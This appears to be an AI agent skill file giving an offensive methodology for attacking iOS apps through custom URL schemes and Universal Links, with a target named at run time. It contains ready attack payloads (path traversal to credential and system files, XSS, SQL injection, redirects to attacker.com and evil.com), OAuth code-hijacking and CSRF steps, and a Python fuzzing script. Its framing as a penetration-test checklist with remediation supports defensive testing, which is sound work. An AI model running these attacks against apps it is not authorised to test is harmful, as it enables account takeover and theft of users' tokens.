---
name: ios-deeplink-attack
description: iOS deep link and Universal Link offensive methodology. Use when attacking custom URL schemes, Universal Link hijacking, open redirect chains, parameter injection, cross-app forgery, and scheme collision vulnerabilities in iOS apps.
allowed-tools:
  - Read
  - Bash
  - Grep
  - Task
---

# iOS Deep Link & Universal Link Attack Methodology

You are attacking the deep link and URL scheme surface of an iOS app. Deep links are frequently exploited for authentication hijacking, parameter injection, cross-app request forgery, and Universal Link takeover.

## Target

Bundle ID or URL scheme: `$ARGUMENTS`

---

## Phase 1: Enumerate Attack Surface

### 1.1 Discover URL Schemes (Static)

```bash
# From Info.plist
plutil -p Target.app/Info.plist | grep -A20 CFBundleURLTypes

# Expected output reveals all registered custom schemes:
# myapp://  targetapp://  somefeature://

# From binary strings (catch dynamically registered schemes)
strings Target.app/Target | grep -E "://[^/]" | sort -u | grep -v "https\|http\|file\|data"

# From source
grep -r "CFBundleURLSchemes\|openURL\|canOpenURL\|handleOpenURL" . --include="*.plist" --include="*.swift" --include="*.m"
```

### 1.2 Discover Universal Links

```bash
# From Info.plist — Associated Domains
plutil -p Info.plist | grep -A5 "com.apple.developer.associated-domains"

# Fetch apple-app-site-association file from each domain
curl https://target.com/.well-known/apple-app-site-association
curl https://target.com/apple-app-site-association

# AASA reveals which paths are Universal Links:
{
  "applinks": {
    "apps": [],
    "details": [{"appID": "TEAMID.com.target.app", "paths": ["/account/*", "/pay/*"]}]
  }
}
```

### 1.3 Map Handlers in Source

```bash
# Find the URL handler
grep -r "application.*openURL\|scene.*openURLContexts\|userActivity\|continueUserActivity" . -A20

# Find route/path dispatch
grep -r "deeplink\|router\|route\|DeeplinkHandler\|URLHandler" . -l
grep -r "switch.*scheme\|switch.*host\|switch.*path\|if.*url\.path" . -A5
```

---

## Phase 2: Custom URL Scheme Attacks

### 2.1 Scheme Hijacking / Collision

Multiple apps can register the same URL scheme. iOS opens whichever app was installed **last**. No uniqueness enforcement.

```
Attack:
1. Register a malicious app with the same scheme as the target (myapp://)
2. Install the malicious app on the victim's device
3. When target app sends a deep link to itself or when victim taps a link,
   the malicious app intercepts it
4. Steal auth codes, tokens, or state parameters from the URL

Real-world impact: OAuth callback hijacking
If the app uses myapp://oauth-callback?code=AUTH_CODE as its OAuth redirect URI,
your malicious app registers the same scheme and steals the auth code.
```

### 2.2 OAuth Authorization Code Hijacking via Custom Scheme

```
1. Identify the OAuth redirect URI: myapp://callback
2. Register a malicious app with scheme: myapp
3. Initiate OAuth from your malicious app using the SAME client_id
   (mobile OAuth clients are public — client_id is in the binary)
4. Victim opens a link to /oauth/authorize?client_id=TARGET_CLIENT_ID&redirect_uri=myapp://callback
5. iOS delivers the code to your malicious app instead of the victim's
6. Exchange code for tokens
```

**Mitigation check (in source):**
```bash
# App should use PKCE — check for code_challenge
grep -r "code_challenge\|code_verifier\|PKCE" . 
# WITHOUT PKCE, a stolen auth code is enough for full account takeover
```

### 2.3 Parameter Injection via Deep Link

Craft deep links that inject unexpected values into the app's internal routing.

```bash
# Enumerate parameters the app accepts
# Read the source handler, then craft:

# Inject into navigation path
myapp://reset-password?token=INJECTED_TOKEN&userId=VICTIM_ID

# Path traversal in file-serving deep links
myapp://preview?file=../../Library/Preferences/com.target.app.plist

# XSS via WebView-loading deep links
myapp://webview?url=javascript:alert(1)
myapp://webview?url=data:text/html,<script>alert(origin)</script>

# Open redirect — load attacker page in trusted WebView
myapp://webview?url=https://attacker.com

# Authentication bypass via manipulated state
myapp://verified?status=true&userId=VICTIM_ID
myapp://subscription?plan=premium&userId=ME
```

---

## Phase 3: Universal Link Attacks

### 3.1 AASA Takeover / Path Misconfiguration

```bash
# Check if AASA paths are overly broad
curl https://target.com/.well-known/apple-app-site-association | python3 -m json.tool

# Flag: paths: ["*"] or paths: ["/*"] — entire domain is Universal Link
# This means EVERY page on the domain opens the app → no web fallback

# Check for subdomain takeover opportunities
# If aasa.target.com is a CNAME to a cloud service you can claim → AASA takeover
dig aasa.target.com CNAME
curl https://aasa.target.com/.well-known/apple-app-site-association
```

### 3.2 Universal Link Downgrade Attack

iOS falls back to Safari if the app isn't installed. This is expected, but:

```
Attack (requires MitM or DNS control):
1. Victim taps a Universal Link: https://target.com/account/verify?token=ABC
2. If you can intercept DNS or HTTP (hotel WiFi, etc.), redirect to:
   https://attacker.com/account/verify?token=ABC  (same path, different domain)
3. Attacker's page receives the verification token
```

### 3.3 Cross-App Request Forgery (CSRF via Deep Link)

If a deep link triggers a sensitive action without CSRF protection:

```
myapp://transfer?to=ATTACKER_ACCOUNT&amount=1000
myapp://settings/update?email=attacker@evil.com
myapp://purchase?item=premium&promo=FREE

Attack: embed these URLs in a webpage or QR code:
<a href="myapp://transfer?to=me&amount=1000">Claim your reward</a>
<img src="myapp://logout">   <!-- can trigger background deep link handling -->
```

---

## Phase 4: Authentication Flow Attacks via Deep Links

### 4.1 Password Reset Token Harvesting

```bash
# Check if password reset is done via deep link
# Pattern: myapp://reset?token=ONE_TIME_TOKEN

# If the app handles this token in a UIOpenURLContext without validating origin:
# An attacker who can log the URL (shared device, clipboard sniff) gets the token
grep -r "resetPassword\|reset-password\|forgot" . -A10
```

### 4.2 Magic Link / OTP via Deep Link

```bash
# myapp://login?magic_token=JWT_OR_OTP
# Vulnerability: if the token isn't bound to the device or doesn't expire quickly:
# 1. Intercept the magic link URL (email client, log, clipboard)
# 2. Open on different device — authenticated as victim
```

---

## Phase 5: Automation — Fuzzing URL Parameters

```python
# deeplink_fuzz.py — fuzz deep link parameters automatically (run on macOS with device connected)
import subprocess, time

BASE_SCHEMES = [
    "myapp://home?",
    "myapp://profile?userId=",
    "myapp://webview?url=",
    "myapp://auth/callback?code=",
]

PAYLOADS = [
    "' OR '1'='1",
    "<script>alert(1)</script>",
    "javascript:alert(1)",
    "data:text/html,<h1>XSS</h1>",
    "file:///etc/passwd",
    "../../etc/passwd",
    "%00",
    "../Library/Preferences/com.target.app.plist",
    "1 UNION SELECT 1,2,3--",
    "https://attacker.com",
]

for scheme in BASE_SCHEMES:
    for payload in PAYLOADS:
        url = f"{scheme}{payload}"
        print(f"[*] Testing: {url}")
        subprocess.run(["xcrun", "simctl", "openurl", "booted", url],
                       capture_output=True)
        # OR for real device via go-ios:
        subprocess.run(["ios", "launch", "--bundleid", "com.target.app", "--args", url],
                       capture_output=True)
        time.sleep(0.5)
```

---

## Phase 6: go-ios / idb for Deep Link Testing on Real Device

```bash
# Launch app with deep link (USB, no jailbreak needed)
ios launch --bundleid com.target.app myapp://attacker-path?param=FUZZ

# Or via ios open
ios open --bundleid com.target.app --url "myapp://webview?url=https://evil.com"

# Monitor for crashes (crashes = potential memory corruption)
ios log --bundleid com.target.app | grep -iE "crash|exception|signal|abort"
```

---

## Checklist

| Test | Finding Type | Severity |
|------|-------------|---------|
| Scheme collision possible | Scheme hijacking | High |
| OAuth redirect via custom scheme, no PKCE | Auth code theft | Critical |
| Deep link opens WebView with URL param | Open redirect / XSS | High |
| Sensitive action via URL, no confirmation | CSRF | High |
| AASA paths too broad (`/*`) | Unintended app routing | Medium |
| Token in URL params | URL-based token leakage | Medium |
| No origin validation on deep link handlers | Injection | High |
| Parameter injection in file paths | Path traversal | High |

---

## Output Format

1. **URL Scheme & Universal Link Inventory** — All registered schemes and AASA paths
2. **Handler Code Map** — Which class/method handles each scheme and what parameters it accepts
3. **Attack Chains** — Step-by-step PoC for each exploitable path
4. **CSRF Surface** — Which actions can be triggered without user confirmation
5. **OAuth Analysis** — Redirect URI, PKCE usage, scheme collision risk
6. **Findings Table** — Severity, MASVS-PLATFORM-1, file:line, PoC, remediation
